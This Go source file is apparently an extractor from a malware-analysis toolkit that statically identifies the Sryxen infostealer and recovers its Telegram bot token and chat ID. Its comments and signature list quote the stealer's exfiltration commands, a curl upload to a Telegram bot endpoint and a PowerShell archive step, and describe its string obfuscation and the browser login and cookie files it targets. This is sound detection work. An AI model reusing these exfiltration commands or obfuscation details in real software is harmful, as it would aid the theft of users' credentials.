// SryxenExtractor — KillStealers family extractor for the Sryxen Stealer
// kit (native x64 C++ "paid source" rewrite, obfusheader.h compile-time
// string obfuscation; source-only corpus, no shipped victim binary).
//
// KillStealers extractor contract (EXTRACTOR_SPEC.md §3): argv[1] = working
// sample path; stdout = [Sryxen] progress lines; Sryxen_extractor_output.json
// written to the CWD and announced with KSEXTRACT:JSONFILE:<path>; exit 0 =
// ran to completion (even when the sample is not this family); non-zero
// only for operational failures.
//
// Config storage (from the v0.3 analysis, work/analysis/sryxen): the Go
// builder's modifySourceFile() rewrites `#define CHAT_ID OBF("%HAT%")` and
// `#define BOT_TOKEN OBF("%BOT_TOKEN%")` in Sryxen.cpp with operator values
// and MSBuild-compiles the stub. In the shipped PE every OBF literal is an
// obfusheader constexpr byte array in .rdata (blob length = strlen+1 incl.
// the NUL) with enc[i] = plain[i] ^ ((key+i)&0xff), key = RND(1,255) baked
// into the inlined decryptor. The stub shells out
// `curl -F "chat_id=<ID>" ... https://api.telegram.org/bot<TOKEN>/sendDocument`.
//
// Identification anchors (analysis anchors.json, all FP-checked unique):
// export name "EndSED" (Segment_Encryption.h dllexport), the 36-byte SED
// xor_key byte sequence, the temp_login_data.sqlite + temp_cookies.sqlite
// pair, plain "Sryxen" literal. "%HAT%" is the leaked-source marker (the
// corpus is exactly such a leak: source tree, no shipped binary).
//
// The sample is parsed statically, never executed. No network. No writes
// outside the CWD JSON artifact.
package main

import (
        "bytes"
        "fmt"
        "os"

        "killstealers/toolsrc/grabberkit"
)

const (
        toolVersion = "1.0.0"
        familyLabel = "Sryxen"
)

// sedXorKey is the 36-byte SED runtime self-encryption key from
// Segment_Encryption.h ('YwAYwAonvsgHUbnoYwAonvsgHUbnnvsgHUbn'),
// stored as a global char[] in .data of compiled builds.
var sedXorKey = []byte{
        0x59, 0x77, 0x41, 0x59, 0x77, 0x41, 0x6f, 0x6e, 0x76, 0x73, 0x67, 0x48, 0x55, 0x62, 0x6e, 0x6f,
        0x59, 0x77, 0x41, 0x6f, 0x6e, 0x76, 0x73, 0x67, 0x48, 0x55, 0x62, 0x6e, 0x6e, 0x76, 0x73, 0x67,
        0x48, 0x55, 0x62, 0x6e,
}

// knownOBF are the Sryxen.cpp exfil literals (lines 70, 163-171). They are
// OBF'd in real builds; a delta-match (d[i]-d[0]==i mod 256) under any key
// both locates the blob and recovers its key — the analysis §5 cross-check.
var knownOBF = []string{
        "https://api.telegram.org/bot",
        "/sendDocument",
        `curl -F "chat_id=`,
        "_SryxenRetrieved.zip",
        "powershell -Command Compress-Archive -Path \"",
}

func main() {
        if len(os.Args) < 2 {
                fmt.Fprintln(os.Stderr, "[Sryxen] usage: sryxenextractor <sample-path>")
                os.Exit(2)
        }
        if err := run(os.Args[1]); err != nil {
                fmt.Fprintf(os.Stderr, "[Sryxen] operational failure: %v\n", err)
                os.Exit(1)
        }
}

func run(path string) error {
        data, err := os.ReadFile(path)
        if err != nil {
                return err
        }
        rep := grabberkit.NewReport(familyLabel, toolVersion, path, data)
        fmt.Printf("[Sryxen] analyzing %s (%d bytes)\n", path, len(data))

        if len(data) > 2 && data[0] == 'M' && data[1] == 'Z' {
                return runPE(data, rep)
        }
        return runSource(data, rep)
}

// runPE handles compiled victim stubs (Built-*.exe) and packed builds.
func runPE(data []byte, rep *grabberkit.Report) error {
        hasEndSED := len(grabberkit.FindASCII(data, "EndSED")) > 0
        hasSEDKey := bytes.Contains(data, sedXorKey)
        hasSQLite := len(grabberkit.FindASCII(data, "temp_login_data.sqlite")) > 0 &&
                len(grabberkit.FindASCII(data, "temp_cookies.sqlite")) > 0
        hasSryxen := len(grabberkit.FindASCII(data, "Sryxen")) > 0

        if !(hasEndSED || hasSEDKey || hasSQLite) {
                if hasSryxen {
                        fmt.Println("[Sryxen] plain 'Sryxen' literal alone is not a family gate; not this family")
                } else {
                        fmt.Println("[Sryxen] no Sryxen markers (EndSED export / SED xor_key / sqlite pair); not this family")
                }
                return rep.EmitChecked()
        }
        rep.Identified = true
        fmt.Printf("[Sryxen] markers: EndSED=%v sed_key=%v sqlite_pair=%v sryxen_literal=%v\n",
                hasEndSED, hasSEDKey, hasSQLite, hasSryxen)
        rep.Components = append(rep.Components, grabberkit.Comp{Type: "stub",
                Detail: "Sryxen Stealer native x64 C++ stub (obfusheader.h compile-time string obfuscation)"})
        if hasEndSED {
                rep.Components = append(rep.Components, grabberkit.Comp{Type: "anti-analysis",
                        Detail: "EndSED export — VEH-based segment self-encryption (SED) terminator"})
        }
        if hasSEDKey {
                rep.Crypto = append(rep.Crypto, grabberkit.CryptoInfo{
                        Scheme: "SED runtime segment self-encryption: XOR with 36-byte key, 0x1F-filled bodies restored via VEH (runtime-only; on-disk code plain)",
                        KeyHex: fmt.Sprintf("%x", sedXorKey),
                })
        }

        fields := map[string]string{}

        // Cross-check literals: locate OBF blobs of the documented exfil strings
        // and recover their keys (known-plaintext delta scan).
        var literals []map[string]any
        for _, want := range knownOBF {
                for _, h := range findOBF(data, want) {
                        literals = append(literals, map[string]any{
                                "plain": want, "off": h.off, "key": h.key,
                        })
                }
        }
        if len(literals) > 0 {
                rep.Config["obf_literals"] = literals
                fmt.Printf("[Sryxen] recovered %d OBF cross-check literals (curl/telegram exfil)\n", len(literals))
        }

        // BOT_TOKEN / CHAT_ID: brute-force the obfuscator over the whole image.
        // Candidate keys per offset derive from the first plaintext byte, so the
        // scan is ~10 keys/offset with early abort (keys 1..255 per RND(1,255)).
        // The scan is offset-invariant (a suffix of a blob decrypts to a suffix
        // of the plaintext under a shifted key), so keep only maximal blobs.
        for _, h := range maximalHits(scanTokenBlobs(data)) {
                fields["telegramBotToken"] = h.text
                rep.AddIoc(h.text)
                fmt.Printf("[Sryxen] BOT_TOKEN blob @0x%x key=0x%02x -> %s\n", h.off, h.key, redact(h.text))
        }
        for _, h := range maximalHits(scanChatBlobs(data)) {
                fields["telegramChatID"] = h.text
                rep.AddIoc(h.text)
                fmt.Printf("[Sryxen] CHAT_ID blob @0x%x key=0x%02x -> %s\n", h.off, h.key, h.text)
        }

        switch {
        case fields["telegramBotToken"] != "" && fields["telegramChatID"] != "":
                rep.Variant = "built_sample"
        case len(literals) > 0:
                rep.Variant = "built_sample"
                rep.ConfigNotes = "obfusheader blobs located and keys recovered (curl/telegram literals) but no token/chat blob matched the validators — values may be malformed or additionally packed"
        default:
                rep.Variant = "identified_no_config"
                rep.ConfigNotes = "family markers present but no obfusheader blob recovered (packed/protected build — the optional Apostle packer hides .rdata layouts)"
        }
        if len(literals) > 0 {
                rep.Crypto = append(rep.Crypto, grabberkit.CryptoInfo{
                        Scheme: "obfusheader.h constexpr string obfuscator: enc[i] = plain[i] ^ ((key+i)&0xff), per-string key RND(1,255); brute-forced with token/chat regex validators per analysis §5",
                })
        }
        rep.Config["fields"] = fields
        fmt.Printf("[Sryxen] identified=true variant=%s fields=%d iocs=%d\n",
                rep.Variant, len(fields), countIocs(rep.Iocs))
        return rep.EmitChecked()
}

// runSource handles the leaked-source corpus shape (no shipped binaries):
// the unbuilt template with placeholders intact, the segment-encryption
// header, and the builder's replacement patterns.
func runSource(data []byte, rep *grabberkit.Report) error {
        hasHat := len(grabberkit.FindASCII(data, "%HAT%")) > 0
        hasBotToken := len(grabberkit.FindASCII(data, "BOT_TOKEN")) > 0
        hasDefine := len(grabberkit.FindASCII(data, `#define CHAT_ID OBF("%HAT%")`)) > 0
        hasEndSED := len(grabberkit.FindASCII(data, "EndSED")) > 0
        hasXorKeyDecl := len(grabberkit.FindASCII(data, "xor_key")) > 0

        if !((hasHat && hasBotToken) || hasDefine || (hasEndSED && hasXorKeyDecl)) {
                fmt.Println("[Sryxen] no Sryxen source-tree markers; not this family")
                return rep.EmitChecked()
        }
        rep.Identified = true
        rep.Variant = "leaked_source"
        fields := map[string]string{}
        switch {
        case hasDefine:
                fields["chatid"] = "%HAT%"
                if len(grabberkit.FindASCII(data, `#define BOT_TOKEN OBF("%BOT_TOKEN%")`)) > 0 {
                        fields["bottoken"] = "%BOT_TOKEN%"
                }
                rep.ConfigNotes = "unbuilt stub source: %HAT%/%BOT_TOKEN% placeholders intact in Sryxen.cpp; the Go builder (build.go modifySourceFile) substitutes the operator's telegramChatID/telegramBotToken before MSBuild"
                rep.Components = append(rep.Components, grabberkit.Comp{Type: "stub_source",
                        Detail: "Sryxen.cpp TG_CONFIG region — CHAT_ID/BOT_TOKEN placeholder defines"})
        case hasHat && hasBotToken:
                fields["chatid"] = "%HAT%"
                fields["bottoken"] = "%BOT_TOKEN%"
                rep.ConfigNotes = "builder source: references the %HAT%/%BOT_TOKEN% replacement vector (build.go modifySourceFile)"
                rep.Components = append(rep.Components, grabberkit.Comp{Type: "builder",
                        Detail: "Go builder placeholder-replacement source"})
        default:
                rep.ConfigNotes = "Segment_Encryption.h: SED xor_key + EndSED export — Sryxen anti-analysis component"
                rep.Components = append(rep.Components, grabberkit.Comp{Type: "anti-analysis",
                        Detail: "Segment_Encryption.h — 36-byte XOR key + EndSED dllexport"})
        }
        rep.Config["fields"] = fields
        fmt.Printf("[Sryxen] identified=true variant=%s (leaked-source corpus shape)\n", rep.Variant)
        return rep.EmitChecked()
}

// ------------------------------------------------------------------ OBF ----

type obfHit struct {
        off  int
        key  int
        text string
}

// maximalHits drops chained suffix hits: a hit h is suppressed when another
// hit h2 carries h.text as a proper suffix at exactly h.off + (len2-len1)
// (the shifted-suffix artifact of the offset-invariant scan).
func maximalHits(hits []obfHit) []obfHit {
        var out []obfHit
        for _, h := range hits {
                suppressed := false
                for _, h2 := range hits {
                        if len(h2.text) > len(h.text) &&
                                h2.off+(len(h2.text)-len(h.text)) == h.off &&
                                h2.text[len(h2.text)-len(h.text):] == h.text {
                                suppressed = true
                                break
                        }
                }
                if !suppressed {
                        out = append(out, h)
                }
        }
        return out
}

func decAt(data []byte, off, i, key int) byte {
        if off+i >= len(data) {
                return 0xff // sentinel: out of range
        }
        return data[off+i] ^ byte((key+i)&0xff)
}

// findOBF locates obfuscator blobs holding a known plaintext: at a true
// blob, d[i]-d[0] == i (mod 256) where d[i] = data[o+i]^plain[i]; the blob's
// trailing NUL must also decrypt cleanly right after the plaintext.
func findOBF(data []byte, plain string) []obfHit {
        var hits []obfHit
        p := []byte(plain)
        for o := 0; o+len(p) < len(data); o++ {
                d0 := data[o] ^ p[0]
                if d0 == 0 {
                        continue // obfusheader keys are 1..255
                }
                ok := true
                for i := 1; i < len(p); i++ {
                        if byte(data[o+i]^p[i])-d0 != byte(i) {
                                ok = false
                                break
                        }
                }
                if !ok {
                        continue
                }
                if decAt(data, o, len(p), int(d0)) != 0 {
                        continue // blob is strlen+1 incl. encrypted NUL
                }
                hits = append(hits, obfHit{off: o, key: int(d0), text: plain})
        }
        return hits
}

// scanTokenBlobs brute-forces BOT_TOKEN blobs: ^\d{6,12}:[A-Za-z0-9_-]{30,60}$
// terminated by the encrypted NUL. The first plaintext byte is a digit, so
// only the 10 keys b^'0'..'9' need testing per offset.
func scanTokenBlobs(data []byte) []obfHit {
        var hits []obfHit
        for o := 0; o < len(data); o++ {
                b0 := data[o]
                for _, c := range []byte("0123456789") {
                        k := int(b0 ^ c)
                        if k == 0 {
                                continue
                        }
                        if s, ok := tokenAt(data, o, k); ok {
                                hits = append(hits, obfHit{off: o, key: k, text: s})
                        }
                }
        }
        return hits
}

func tokenAt(data []byte, off, key int) (string, bool) {
        i := 0
        for ; i < 13; i++ { // 6..12 digits
                c := decAt(data, off, i, key)
                if c < '0' || c > '9' {
                        break
                }
        }
        if i < 6 || i > 12 {
                return "", false
        }
        if decAt(data, off, i, key) != ':' {
                return "", false
        }
        j := i + 1
        for ; j < i+1+61; j++ { // 30..60 secret chars
                c := decAt(data, off, j, key)
                if !(c >= 'A' && c <= 'Z' || c >= 'a' && c <= 'z' || c >= '0' && c <= '9' || c == '-' || c == '_') {
                        break
                }
        }
        if j-(i+1) < 30 || j-(i+1) > 60 {
                return "", false
        }
        if decAt(data, off, j, key) != 0 { // encrypted NUL terminator
                return "", false
        }
        plain := make([]byte, j)
        for x := 0; x < j; x++ {
                plain[x] = decAt(data, off, x, key)
        }
        return string(plain), true
}

// scanChatBlobs brute-forces CHAT_ID blobs: ^-?\d{6,15}$ + encrypted NUL.
// First plaintext byte is '-' or a digit → 11 candidate keys per offset.
func scanChatBlobs(data []byte) []obfHit {
        var hits []obfHit
        for o := 0; o < len(data); o++ {
                b0 := data[o]
                for _, c := range []byte("-0123456789") {
                        k := int(b0 ^ c)
                        if k == 0 {
                                continue
                        }
                        if s, ok := chatAt(data, o, k); ok {
                                hits = append(hits, obfHit{off: o, key: k, text: s})
                        }
                }
        }
        return hits
}

func chatAt(data []byte, off, key int) (string, bool) {
        n := 0
        if decAt(data, off, 0, key) == '-' {
                n = 1
        }
        i := n
        for ; i < n+16; i++ { // 6..15 digits
                c := decAt(data, off, i, key)
                if c < '0' || c > '9' {
                        break
                }
        }
        if i-n < 6 || i-n > 15 {
                return "", false
        }
        if decAt(data, off, i, key) != 0 {
                return "", false
        }
        plain := make([]byte, i)
        for x := 0; x < i; x++ {
                plain[x] = decAt(data, off, x, key)
        }
        return string(plain), true
}

func redact(s string) string {
        // progress lines keep the operator secret truncated
        if len(s) > 14 {
                return s[:10] + fmt.Sprintf("...(%d chars)", len(s))
        }
        return s
}

func countIocs(i *grabberkit.Iocs) int {
        if i == nil {
                return 0
        }
        return len(i.DiscordWebhooks) + len(i.TelegramTokens) + len(i.TelegramChats) +
                len(i.C2) + len(i.Gates) + len(i.BtcWallets) + len(i.EthWallets) + len(i.Other)
}
